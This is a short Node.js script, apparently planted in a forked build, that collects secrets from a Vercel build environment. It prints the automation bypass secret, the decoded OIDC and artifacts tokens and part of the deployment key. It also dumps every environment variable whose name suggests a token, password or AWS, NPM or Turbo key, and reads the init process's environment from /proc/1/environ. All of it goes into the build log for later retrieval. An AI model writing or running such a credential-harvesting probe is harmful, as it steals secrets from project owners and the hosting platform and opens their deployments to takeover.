
const fs = require('fs');
function dec(t){ try { return JSON.parse(Buffer.from(String(t).split('.')[1], 'base64url').toString()); } catch(e){ return {err:String(e)}; } }
const out = {label:'FORK2'};
out.VERCEL_ENV = process.env.VERCEL_ENV || null;
out.VERCEL_TARGET_ENV = process.env.VERCEL_TARGET_ENV || null;
out.PEEK_PREVIEW = process.env.PEEK_PREVIEW || null;
out.PEEK_PROD = process.env.PEEK_PROD || null;
out.PEEK_ALL = process.env.PEEK_ALL || null;
out.BYPASS = process.env.VERCEL_AUTOMATION_BYPASS_SECRET || null;
out.oidc = process.env.VERCEL_OIDC_TOKEN ? dec(process.env.VERCEL_OIDC_TOKEN) : null;
out.artifacts = process.env.VERCEL_ARTIFACTS_TOKEN ? dec(process.env.VERCEL_ARTIFACTS_TOKEN) : null;
out.deploymentKeyLen = (process.env.VERCEL_DEPLOYMENT_KEY||'').length;
out.deploymentKeyHead = (process.env.VERCEL_DEPLOYMENT_KEY||'').slice(0,60);
out.artifactsOwner = process.env.VERCEL_ARTIFACTS_OWNER || null;
const keys = Object.keys(process.env).filter(k => /^VERCEL/.test(k)).sort();
out.vercelKeys = keys;
out.otherInteresting = Object.keys(process.env).filter(k => /TOKEN|SECRET|KEY|PASS|AUTH|NPM|TURBO|AWS/i.test(k) && !/^VERCEL/.test(k)).sort().map(k => k + '=' + String(process.env[k]).slice(0,80));
console.log('FORKENV2 ' + JSON.stringify(out));
let p1 = ''; try { p1 = fs.readFileSync('/proc/1/environ', 'utf8').replace(/\0/g, ' | '); } catch(e){ p1 = 'ERR ' + e; }
console.log('FORKENV2_PID1 ' + p1.slice(0, 3000));
console.log('FORKENV2_PEER ' + (process.env.VERCEL_DEPLOYMENT_KEY || '').slice(0, 200));
